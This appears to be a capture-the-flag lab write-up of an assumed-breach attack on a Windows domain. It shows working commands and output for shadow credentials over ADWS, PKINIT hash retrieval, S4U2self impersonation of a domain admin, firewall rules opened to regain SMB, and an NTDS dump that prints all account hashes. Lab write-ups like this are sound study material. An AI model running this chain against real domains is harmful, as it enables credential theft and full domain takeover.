# Objective and initial access
Millennium Corp recently underwent a penetration test that revealed significant exposure through SMB and LDAP based attack paths. In response, the organization rapidly implemented host-based firewall restrictions and hardened traditional network services across the environment.

Believing these mitigations to be sufficient, Millennium Corp has commissioned a follow-up internal black box penetration assessment from the HackSmarter team under an **assumed breach scenario**.

As the operator, you are placed inside the corporate network. Traditional lateral movement paths such as SMB and LDAP are heavily restricted or monitored, forcing you to _**heavily rethink**_ conventional Active Directory enumeration and attack strategies.

Your objective is to:

- Enumerate the environment under constrained network conditions
- Identify alternative attack surfaces beyond SMB and LDAP
- Escalate privileges to achieve full domain compromise and prove post compromise.

Millennium Corp believes their defenses have closed the gaps exposed in their previous assessment.

Your task is to prove otherwise.

```python
Username: tester
Password: Pencil Testers
```

# Enumeration
## Open ports
```python
❯❯❯ nmap -p- --min-rate=1000 -sT -Pn 10.1.224.2 -vv

Host is up, received user-set (0.095s latency).
Scanned at 2026-12-08 17:09:09 GMT for 193s
Not shown: 65519 filtered tcp ports (no-response)
PORT      STATE SERVICE          REASON
53/tcp    open  domain           syn-ack
88/tcp    open  kerberos-sec     syn-ack
135/tcp   open  msrpc            syn-ack
139/tcp   open  netbios-ssn      syn-ack
464/tcp   open  kpasswd5         syn-ack
593/tcp   open  http-rpc-epmap   syn-ack
3268/tcp  open  globalcatLDAP    syn-ack
3269/tcp  open  globalcatLDAPssl syn-ack
3389/tcp  open  ms-wbt-server    syn-ack
9389/tcp  open  adws             syn-ack
49161/tcp open  unknown          syn-ack
49664/tcp open  unknown          syn-ack
49669/tcp open  unknown          syn-ack
65479/tcp open  unknown          syn-ack
65513/tcp open  unknown          syn-ack
65524/tcp open  unknown          syn-ack

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 193.86 seconds
```

So going off the description, the client claim SMB and LDAP are in a `hardened state`, off of the scans i can see both ports are filtered and likely only open internally 
## Nmap
```python
❯❯❯ nmap -p 53,88,135,139,464,593,3268,3269,3389,5985,9389 -A --min-rate=1000 -sT -Pn 10.1.224.2                               
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-08 17:16 +0000
Nmap scan report for 10.1.224.2
Host is up (0.095s latency).

PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-08 17:16:09Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: MILLENNIUM.CORP, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.MILLENNIUM.CORP
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.MILLENNIUM.CORP
| Not valid before: 2026-06-18T14:23:05
|_Not valid after:  2027-06-18T14:23:05
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: MILLENNIUM.CORP, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.MILLENNIUM.CORP
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.MILLENNIUM.CORP
| Not valid before: 2026-06-18T14:23:05
|_Not valid after:  2027-06-18T14:23:05
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=DC01.MILLENNIUM.CORP
| Not valid before: 2026-12-07T17:04:49
|_Not valid after:  2027-06-08T17:04:49
|_ssl-date: 2026-12-08T17:17:18+00:00; -1s from scanner time.
| rdp-ntlm-info: 
|   Target_Name: MILLENNIUM
|   NetBIOS_Domain_Name: MILLENNIUM
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: MILLENNIUM.CORP
|   DNS_Computer_Name: DC01.MILLENNIUM.CORP
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-08T17:16:58+00:00
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp open  mc-nmf        .NET Message Framing
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
Network Distance: 3 hops
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

From this nmap scan i have the domain and the dc host name

# Soaphound collection

```python
❯❯❯ soaphound -dc dc01.millennium.corp -d millennium.corp -u tester -p 'Pencil Testers' --zip


     .oooooo..o                                oooo                                                .o8                             
    d8P'    `Y8                                `888                                               "888                             
    Y88bo.       .ooooo.   .oooo.   oo.ooooo.   888 .oo.    .ooooo.  oooo  oooo  ooo. .oo.    .oooo888      oo.ooooo.  oooo    ooo 
     `"Y8888o.  d88' `88b `P  )88b   888' `88b  888P"Y88b  d88' `88b `888  `888  `888P"Y88b  d88' `888       888' `88b  `88.  .8'  
         `"Y88b 888   888  .oP"888   888   888  888   888  888   888  888   888   888   888  888   888       888   888   `88..8'   
    oo     .d8P 888   888 d8(  888   888   888  888   888  888   888  888   888   888   888  888   888  .o.  888   888    `888'    
    8""88888P'  `Y8bod8P' `Y888""8o  888bod8P' o888o o888o `Y8bod8P'  `V88V"V8P' o888o o888o `Y8bod88P" Y8P  888bod8P'     .8'     
                                     888                                                                     888       .o..P'      
                                    o888o                                                                   o888o      `Y8P'       
                                                                                                        (made by @belettet1m0ree)
    
[INFO] Initiating SOAPHound cache generation to ./Cache.json...
[INFO] Cache.json saved to ./Cache.json
[INFO] Start collecting ...
[INFO] Domains collected : 1
[INFO] Containers collected : 19
[INFO] GPOs collected : 2
[WARNING] Query '(objectClass=msWMI-Som)' returned 0 objects
[INFO] WMI filters collected : 0
[WARNING] Query '(objectClass=trustedDomain)' returned 0 objects
[INFO] Trusts collected: 0
Number of trusts collected: 0
[WARNING] SYSVOL SMB connection failed (dc01.millennium.corp): [Errno Connection error (dc01.millennium.corp:445)] timed out
[INFO] SYSVOL unreachable — GPOChanges will be empty
[INFO] OUs collected : 4
[INFO] Groups collected : 48
[INFO] Users collected : 6
[INFO] Computers collected: 1

========== Summary of session users connected on machines ==========
====================================================
Zip file created at : 20261208180024_bloodhound.zip
[+] Collection completed in 20.8s
```

I can use this tool to collect the data, and then ill ingest this into bloodhound

![](Pasted%20image%2020261208180501.png)

My user has GenericAll (FullControl) over the `sully` user

However the tools to use for this instance is small since i cannot interact with LDAP or SMB

# Compromising `sully`

https://github.com/logangoins/soapy

https://github.com/logangoins/SOAPy/wiki

https://specterops.io/blog/2025/07/25/make-sure-to-use-soapy-an-operators-guide-to-stealthy-ad-collection-using-adws/

Ill use this tool which can make modifications through the ADWS protocol

https://github.com/logangoins/SOAPy/wiki/Post%E2%80%90Exploitation#writing-evasive-shadow-credentials

This tool can add ShadowCredentials, this will be perfect if the domain supports PKINIT

```python
❯❯❯ SOAPy millennium.corp/tester:'Pencil Testers'@dc01.millennium.corp --shadow-creds add --shadow-target sully
[*] Searching for target account: sully
[*] Connecting to dc01.millennium.corp for resource:Enumeration
[+] Target found: CN=Sully,OU=ITOps,OU=Departments,DC=MILLENNIUM,DC=CORP
[*] Generating certificate...
[+] Certificate generated
[*] Generating KeyCredential...
[+] KeyCredential generated with DeviceID: 4d0bc099-15dd-ddec-f8cb-1e6b72168c2b
[*] Connecting to dc01.millennium.corp for resource:Enumeration
[*] Updating msDS-KeyCredentialLink attribute...
[*] Connecting to dc01.millennium.corp for resource:Resource
[+] Successfully updated msDS-KeyCredentialLink
[*] No filename provided, using: iogTUvMz
[*] No password provided, using: NwunSv1TRhDsHWyq9ccv
/home/kali/.local/share/pipx/venvs/soapy/lib/python3.14/site-packages/src/shadow_credentials.py:145: CryptographyDeprecationWarning: Parsed a serial number which wasn't positive (i.e., it was negative or zero), which is disallowed by RFC 5280. Loading this certificate will cause an exception in a future release of cryptography.
  cert_obj = x509.load_pem_x509_certificate(pem_cert_data, default_backend())
[+] Saved PFX certificate: iogTUvMz.pfx
[+] PFX password: NwunSv1TRhDsHWyq9ccv
```

I now have a PFX i can auth with

```python
❯❯❯ certipy-ad auth -pfx iogTUvMz.pfx -dc-ip 10.1.224.2 -username sully -password 'NwunSv1TRhDsHWyq9ccv' -domain millennium.corp
Certipy v5.1.0 - by Oliver Lyak (ly4k)

/usr/lib/python3/dist-packages/certipy/lib/certificate.py:662: CryptographyDeprecationWarning: Parsed a serial number which wasn't positive (i.e., it was negative or zero), which is disallowed by RFC 5280. Loading this certificate will cause an exception in a future release of cryptography.
  return pkcs12.load_key_and_certificates(pfx, password)[:-1]
[*] Certificate identities:
[*]     No identities found in this certificate
[!] Could not find identity in the provided certificate
[*] Using principal: 'sully@millennium.corp'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'sully.ccache'
[*] Wrote credential cache to 'sully.ccache'
[*] Trying to retrieve NT hash for 'sully'
[*] Got hash for 'sully@millennium.corp': aad3b435b51404eeaad3b435b51404ee:7824282ac1df535de6726dac2b68556e
```

I now have the NT hash for this user

# Domain Admin

![931](Pasted%20image%2020261208183703.png)

```python
❯❯❯ SOAPy MILLENNIUM.CORP/sully@DC01.MILLENNIUM.CORP -k --shadow-creds add --shadow-target 'DC01$'
[*] Searching for target account: DC01$
[*] Connecting to DC01.MILLENNIUM.CORP for resource:Enumeration
[+] Target found: CN=DC01,OU=Domain Controllers,DC=MILLENNIUM,DC=CORP
[*] Generating certificate...
[+] Certificate generated
[*] Generating KeyCredential...
[+] KeyCredential generated with DeviceID: 5fbf22cf-8db9-6a51-6410-ee317c29e5ca
[*] Connecting to DC01.MILLENNIUM.CORP for resource:Enumeration
[*] Updating msDS-KeyCredentialLink attribute...
[*] Connecting to DC01.MILLENNIUM.CORP for resource:Resource
[+] Successfully updated msDS-KeyCredentialLink
[*] No filename provided, using: xWQadi8A
[*] No password provided, using: YjEkJ8MXCR91kr9FeyHa
/home/kali/.local/share/pipx/venvs/soapy/lib/python3.14/site-packages/src/shadow_credentials.py:145: CryptographyDeprecationWarning: Parsed a serial number which wasn't positive (i.e., it was negative or zero), which is disallowed by RFC 5280. Loading this certificate will cause an exception in a future release of cryptography.
  cert_obj = x509.load_pem_x509_certificate(pem_cert_data, default_backend())
[+] Saved PFX certificate: xWQadi8A.pfx
[+] PFX password: YjEkJ8MXCR91kr9FeyHa
```

Since i have GenericWrite i can do Shadow creds once again!

```python
❯❯❯ certipy-ad auth -pfx xWQadi8A.pfx -password 'YjEkJ8MXCR91kr9FeyHa' -dc-ip 10.1.224.2 -domain MILLENNIUM.CORP -username 'DC01$'
Certipy v5.1.0 - by Oliver Lyak (ly4k)

/usr/lib/python3/dist-packages/certipy/lib/certificate.py:662: CryptographyDeprecationWarning: Parsed a serial number which wasn't positive (i.e., it was negative or zero), which is disallowed by RFC 5280. Loading this certificate will cause an exception in a future release of cryptography.
  return pkcs12.load_key_and_certificates(pfx, password)[:-1]
[*] Certificate identities:
[*]     No identities found in this certificate
[!] Could not find identity in the provided certificate
[*] Using principal: 'dc01$@millennium.corp'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'dc01.ccache'
[*] Wrote credential cache to 'dc01.ccache'
[*] Trying to retrieve NT hash for 'dc01$'
[*] Got hash for 'dc01$@millennium.corp': aad3b435b51404eeaad3b435b51404ee:2608b492dbdf2163d00a7804c8aed4b7
```

Now i have NT hash and a TGT for the `dc01$` account

```python
❯❯❯ export KRB5CCNAME=dc01.ccache 

❯❯❯ getST.py -impersonate athena -dc-ip 10.1.224.2 -k -no-pass 'MILLENNIUM.CORP/DC01$' -self -altservice HTTP/DC01.MILLENNIUM.CORP
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Impersonating athena
[*] Requesting S4U2self
[*] Changing service from DC01$@MILLENNIUM.CORP to HTTP/DC01.MILLENNIUM.CORP@MILLENNIUM.CORP
[*] Saving ticket in athena@HTTP_DC01.MILLENNIUM.CORP@MILLENNIUM.CORP.ccache
```

Then i can impersonate the `athena` user, from bloodhound i can see this user is a DA

```python
❯❯❯ export KRB5CCNAME=athena@HTTP_DC01.MILLENNIUM.CORP@MILLENNIUM.CORP.ccache

❯❯❯ evil-winrm -i DC01.MILLENNIUM.CORP -r MILLENNIUM.CORP
                                        
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
                                        
Info: Connection successful
*Evil-WinRM* PS C:\Users\ATHENA\Documents>

*Evil-WinRM* PS C:\Users\Administrator\Desktop> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                            Description                                                        State
========================================= ================================================================== =======
SeIncreaseQuotaPrivilege                  Adjust memory quotas for a process                                 Enabled
SeMachineAccountPrivilege                 Add workstations to domain                                         Enabled
SeSecurityPrivilege                       Manage auditing and security log                                   Enabled
SeTakeOwnershipPrivilege                  Take ownership of files or other objects                           Enabled
SeLoadDriverPrivilege                     Load and unload device drivers                                     Enabled
SeSystemProfilePrivilege                  Profile system performance                                         Enabled
SeSystemtimePrivilege                     Change the system time                                             Enabled
SeProfileSingleProcessPrivilege           Profile single process                                             Enabled
SeIncreaseBasePriorityPrivilege           Increase scheduling priority                                       Enabled
SeCreatePagefilePrivilege                 Create a pagefile                                                  Enabled
SeBackupPrivilege                         Back up files and directories                                      Enabled
SeRestorePrivilege                        Restore files and directories                                      Enabled
SeShutdownPrivilege                       Shut down the system                                               Enabled
SeDebugPrivilege                          Debug programs                                                     Enabled
SeSystemEnvironmentPrivilege              Modify firmware environment values                                 Enabled
SeChangeNotifyPrivilege                   Bypass traverse checking                                           Enabled
SeRemoteShutdownPrivilege                 Force shutdown from a remote system                                Enabled
SeUndockPrivilege                         Remove computer from docking station                               Enabled
SeEnableDelegationPrivilege               Enable computer and user accounts to be trusted for delegation     Enabled
SeManageVolumePrivilege                   Perform volume maintenance tasks                                   Enabled
SeImpersonatePrivilege                    Impersonate a client after authentication                          Enabled
SeCreateGlobalPrivilege                   Create global objects                                              Enabled
SeIncreaseWorkingSetPrivilege             Increase a process working set                                     Enabled
SeTimeZonePrivilege                       Change the time zone                                               Enabled
SeCreateSymbolicLinkPrivilege             Create symbolic links                                              Enabled
SeDelegateSessionUserImpersonatePrivilege Obtain an impersonation token for another user in the same session Enabled
*Evil-WinRM* PS C:\Users\Administrator\Desktop>
```

Domain Admin!

```python
*Evil-WinRM* PS C:\Users\Administrator\Desktop> New-NetFirewallRule -DisplayName "SMB" -Direction Inbound -Protocol TCP -LocalPort 445 -Action Allow


Name                          : {f3e6e9e9-45a8-4588-ac6a-ff3acbe5c66a}
DisplayName                   : SMB
Description                   :
DisplayGroup                  :
Group                         :
Enabled                       : True
Profile                       : Any
Platform                      : {}
Direction                     : Inbound
Action                        : Allow
EdgeTraversalPolicy           : Block
LooseSourceMapping            : False
LocalOnlyMapping              : False
Owner                         :
PrimaryStatus                 : OK
Status                        : The rule was parsed successfully from the store. (65536)
EnforcementStatus             : NotApplicable
PolicyStoreSource             : PersistentStore
PolicyStoreSourceType         : Local
RemoteDynamicKeywordAddresses : {}
PolicyAppId                   :



*Evil-WinRM* PS C:\Users\Administrator\Desktop> New-NetFirewallRule -DisplayName "LDAP" -Direction Inbound -Protocol TCP -LocalPort 389 -Action Allow


Name                          : {bccf293e-2c0e-4240-b14f-1866585527ef}
DisplayName                   : LDAP
Description                   :
DisplayGroup                  :
Group                         :
Enabled                       : True
Profile                       : Any
Platform                      : {}
Direction                     : Inbound
Action                        : Allow
EdgeTraversalPolicy           : Block
LooseSourceMapping            : False
LocalOnlyMapping              : False
Owner                         :
PrimaryStatus                 : OK
Status                        : The rule was parsed successfully from the store. (65536)
EnforcementStatus             : NotApplicable
PolicyStoreSource             : PersistentStore
PolicyStoreSourceType         : Local
RemoteDynamicKeywordAddresses : {}
PolicyAppId                   :



*Evil-WinRM* PS C:\Users\Administrator\Desktop> New-NetFirewallRule -DisplayName "LDAPS" -Direction Inbound -Protocol TCP -LocalPort 636 -Action Allow


Name                          : {f6a3aafe-850e-4a0f-b7ea-18d5f995acb3}
DisplayName                   : LDAPS
Description                   :
DisplayGroup                  :
Group                         :
Enabled                       : True
Profile                       : Any
Platform                      : {}
Direction                     : Inbound
Action                        : Allow
EdgeTraversalPolicy           : Block
LooseSourceMapping            : False
LocalOnlyMapping              : False
Owner                         :
PrimaryStatus                 : OK
Status                        : The rule was parsed successfully from the store. (65536)
EnforcementStatus             : NotApplicable
PolicyStoreSource             : PersistentStore
PolicyStoreSourceType         : Local
RemoteDynamicKeywordAddresses : {}
PolicyAppId                   :



*Evil-WinRM* PS C:\Users\Administrator\Desktop> 
```

Now ill set the action to allow on the blocked ports, so i can dump NTDS

```python
❯❯❯ nxc smb dc01 --use-kcache --ntds                                                   
SMB         dc01            445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:MILLENNIUM.CORP) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         dc01            445    DC01             [+] MILLENNIUM.CORP\athena from ccache (Pwn3d!)
SMB         dc01            445    DC01             [+] Dumping the NTDS, this could take a while so go grab a redbull...
SMB         dc01            445    DC01             Administrator:500:aad3b435b51404eeaad3b435b51404ee:4366ec0f86e29be2a4a5e87a1ba922ec:::
SMB         dc01            445    DC01             Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
SMB         dc01            445    DC01             krbtgt:502:aad3b435b51404eeaad3b435b51404ee:5c72593d9552612093430f0b40d112bc:::
SMB         dc01            445    DC01             MILLENNIUM.CORP\tester:1105:aad3b435b51404eeaad3b435b51404ee:879aa860ba74fd41c5c05addd70a1a77:::
SMB         dc01            445    DC01             MILLENNIUM.CORP\ATHENA:1106:aad3b435b51404eeaad3b435b51404ee:ab3771ce4ec53c16e4feae2b331cb9fe:::
SMB         dc01            445    DC01             MILLENNIUM.CORP\Sully:1107:aad3b435b51404eeaad3b435b51404ee:7824282ac1df535de6726dac2b68556e:::
SMB         dc01            445    DC01             DC01$:1000:aad3b435b51404eeaad3b435b51404ee:2608b492dbdf2163d00a7804c8aed4b7:::
SMB         dc01            445    DC01             [+] Dumped 7 NTDS hashes to /home/kali/.nxc/logs/ntds/DC01_dc01_2026-12-08_201830.ntds of which 6 were added to the database
SMB         dc01            445    DC01             [*] To extract only enabled accounts from the output file, run the following command: 
SMB         dc01            445    DC01             [*] grep -iv disabled /home/kali/.nxc/logs/ntds/DC01_dc01_2026-12-08_201830.ntds | cut -d ':' -f1
```

Now i can use the `krbtgt` NT hash to complete the lab, this lab was not after flags it wanted the NT hash of the `krbtgt` account

